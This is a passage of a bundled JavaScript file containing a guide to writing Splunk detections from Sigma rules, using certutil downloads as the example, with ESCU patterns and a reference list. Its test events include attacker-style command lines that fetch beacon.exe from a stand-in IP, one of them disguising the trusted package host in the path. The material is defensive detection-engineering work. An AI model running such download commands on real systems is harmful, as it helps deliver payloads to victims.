> The parent must be the deployment agent at its full path, which takes administrator rights to write to, and the URL must start with the package server's scheme and host. The leading space in \`' https://pkg.contoso.com/'\` makes the URL begin as its own argument, so \`http://203.0.113.7/pkg.contoso.com/\` doesn't satisfy it.

\`\`\`sigma live targets="splunk,splunk@splunk_cim" focus="7-13"
title: Certutil download
id: 5d8e2f1a-3c4b-4a6d-9e7f-1b2c3d4e5f60
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    - Image|endswith: '\\certutil.exe'
    - OriginalFileName: 'CertUtil.exe'
  selection_cli:
    CommandLine|contains|windash:
      - '-urlcache'
      - '-verifyctl'
  condition: all of selection_*
level: medium
\`\`\`
\`\`\`json events
[
  {"_expect": true, "_note": "An attacker in a cmd shell downloads a payload with certutil", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "OriginalFileName": "CertUtil.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "certutil.exe -urlcache -f http://203.0.113.7/beacon.exe C:\\\\Users\\\\Public\\\\b.exe"},
  {"_expect": true, "_note": "An attacker hides the trusted package host in the download path", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "OriginalFileName": "CertUtil.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "certutil.exe -urlcache -f http://203.0.113.7/pkg.contoso.com/beacon.exe C:\\\\Users\\\\Public\\\\b.exe"},
  {"_expect": false, "_note": "The SCCM agent downloads an installer from the internal package server", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "OriginalFileName": "CertUtil.exe", "ParentImage": "C:\\\\Windows\\\\CCM\\\\CcmExec.exe", "CommandLine": "certutil.exe -urlcache -f https://pkg.contoso.com/agent/7.2.msi C:\\\\Windows\\\\ccmcache\\\\a.msi"},
  {"_expect": false, "_note": "A user in a cmd shell hashes an installer with certutil", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "OriginalFileName": "CertUtil.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "certutil.exe -hashfile C:\\\\Temp\\\\a.msi SHA256"}
]
\`\`\`
\`\`\`yaml filter focus="9-11"
title: Deployment agent fetches packages
logsource:
  product: windows
  category: process_creation
filter:
  rules:
    - 5d8e2f1a-3c4b-4a6d-9e7f-1b2c3d4e5f60 # Certutil download
  selection:
    ParentImage: 'C:\\Windows\\CCM\\CcmExec.exe'
    CommandLine|contains: ' https://pkg.contoso.com/'
  condition: not selection
\`\`\`

On \`splunk@splunk_cim\` the same filter becomes \`Processes.parent_process_path\` and \`Processes.process\` terms inside the data model search.

## Learning from ESCU

Splunk's [security_content](https://github.com/splunk/security_content) repository, shipped as ESCU (Enterprise Security Content Update), is the best reference for a finished Splunk detection. Most of its detections share one shape.

\`\`\`spl [ESCU pattern]
| tstats \`security_content_summariesonly\` count min(_time) as firstTime
    from datamodel=Endpoint.Processes
    where Processes.process_name="certutil.exe" Processes.process="*urlcache*"
    by Processes.dest Processes.user Processes.process
| \`drop_dm_object_name(Processes)\`
| \`certutil_download_filter\`
\`\`\`

Four of its habits are worth copying into your own rules.

| In the detection file | Use |
|---|---|
| \`type\` | \`TTP\` is meant to alert on its own and \`Hunting\` runs by hand. \`Anomaly\` and \`Correlation\` expect Enterprise Security's [risk index](/docs/correlation#risk-based-alerting) |
| \`_filter\` macro at the end | Ships as \`search *\`, so local allow-lists survive content updates |
| \`drilldown_searches\` | The searches an analyst opens from the alert |
| \`tests\` | Replay recordings from [splunk/attack_data](https://github.com/splunk/attack_data) |

Compare each converted Sigma rule with the ESCU detection for the same technique, such as [Windows File Download Via CertUtil](https://github.com/splunk/security_content/blob/develop/detections/endpoint/windows_file_download_via_certutil.yml), and borrow its drilldowns.

## References

- [pySigma Splunk backend](https://github.com/SigmaHQ/pySigma-backend-splunk)
- [Splunk Add-on for Microsoft Windows](https://splunkbase.splunk.com/app/742)
- [Splunk Add-on for Sysmon](https://splunkbase.splunk.com/app/5709)
- [Splunk CIM overview](https://help.splunk.com/en/data-management/common-information-model/8.9/introduction/overview-of-the-splunk-common-information-model)
- [Splunk CIM: Endpoint data model](https://help.splunk.com/en/data-management/common-information-model/8.9/data-models/endpoint)
- [Splunk: Accelerate data models](https://help.splunk.com/en/splunk-enterprise/manage-knowledge-objects/knowledge-management-manual/9.4/use-data-summaries-to-accelerate-searches/accelerate-data-models)
- [Splunk: tstats](https://help.splunk.com/en/splunk-enterprise/search/spl-search-reference/9.4/search-commands/tstats)
- [Splunk: Write better searches](https://help.splunk.com/en/splunk-enterprise/search/search-manual/9.4/optimizing-searches/write-better-searches)
- [Splunk: Time modifiers (_index_earliest)](https://help.splunk.com/en/splunk-enterprise/search/spl-search-reference/9.4/time-format-variables-and-modifiers/time-modifiers)
- [Splunk: savedsearches.conf spec (9.4)](https://github.com/splunk/vscode-extension-splunk/blob/master/spec_files/9.4/savedsearches.conf.spec)
- [Splunk: props.conf spec (9.4)](https://github.com/splunk/vscode-extension-splunk/blob/master/spec_files/9.4/props.conf.spec)
- [Splunk: transforms.conf spec (9.4)](https://github.com/splunk/vscode-extension-splunk/blob/master/spec_files/9.4/transforms.conf.spec)
- [Splunk: alert_actions.conf spec (9.4)](https://github.com/splunk/vscode-extension-splunk/blob/master/spec_files/9.4/alert_actions.conf.spec)
- [Splunk: Validated architectures, topology selection](https://help.splunk.com/en/splunk-enterprise/get-started/splunk-validated-architectures/splunk-platform-indexing-and-search/topology-selection-guidance)
- [Splunk: Validated architecture for the Splunk Operator](https://help.splunk.com/en/splunk-enterprise/get-started/splunk-validated-architectures/applied-svas/splunk-operator-for-kubernetes)
- [Splunk: Syslog data collection](https://help.splunk.com/en/splunk-enterprise/get-started/splunk-validated-architectures/getting-data-in-forwarding-and-preprocessing/syslog-data-collection)
- [Splunk: Configuration parameters and the data pipeline](https://help.splunk.com/en/data-management/splunk-enterprise-admin-manual/9.4/administer-splunk-enterprise-with-configuration-files/configuration-parameters-and-the-data-pipeline)
- [Splunk Lantern: Configuring new source types](https://lantern.splunk.com/Splunk_Platform/Product_Tips/Data_Management/Configuring_new_source_types)
- [Splunk: Use a webhook alert action](https://help.splunk.com/en/splunk-enterprise/alert-and-respond/alerting-manual/9.4/configure-alert-actions/use-a-webhook-alert-action)
- [Splunk: Throttle alerts](https://help.splunk.com/en/splunk-enterprise/alert-and-respond/alerting-manual/9.4/manage-alert-trigger-conditions-and-throttling/throttle-alerts)
- [Splunk: Schedule windows vs. skewing](https://www.splunk.com/en_us/blog/platform/schedule-windows-vs-skewing.html)
- [Splunk: Are you skipping? Please read](https://www.splunk.com/en_us/blog/tips-and-tricks/are-you-skipping-please-read.html?locale=en_us)
- [Splunk contentctl: ESCU default TTP schedule](https://github.com/splunk/contentctl/blob/main/contentctl/templates/deployments/escu_default_configuration_ttp.yml)
- [Splunk security_content (ESCU)](https://github.com/splunk/security_content)
- [ESCU: wineventlog_security macro](https://github.com/splunk/security_content/blob/develop/macros/wineventlog_security.yml)
- [ESCU: summariesonly_config macro](https://github.com/splunk/security_content/blob/develop/macros/summariesonly_config.yml)
- [ESCU: Windows File Download Via CertUtil](https://github.com/splunk/security_content/blob/develop/detections/endpoint/windows_file_download_via_certutil.yml)
- [splunk/attack_data](https://github.com/splunk/attack_data)
- [SigmaHQ threat hunting rules](https://github.com/SigmaHQ/sigma/tree/master/rules-threat-hunting)
- [SigmaHQ: Suspicious Download Via Certutil.EXE](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_certutil_download.yml)
- [LOLBAS: Certutil](https://lolbas-project.github.io/lolbas/Binaries/Certutil/)
- [Sophos X-Ops: RDP queries for investigation](https://www.sophos.com/en-us/blog/remote-desktop-protocol-queries-for-investigation)
- [Event 4625: An account failed to log on](https://learn.microsoft.com/en-us/windows/security/threat-protection/auditing/event-4625)
- [ASD's ACSC: Best practices for event logging and threat detection](https://www.cyber.gov.au/business-government/detecting-responding-to-threats/event-logging/best-practices-for-event-logging-and-threat-detection)
`;export{e as default};
//# sourceMappingURL=splunk-yXjG-Bf4.js.map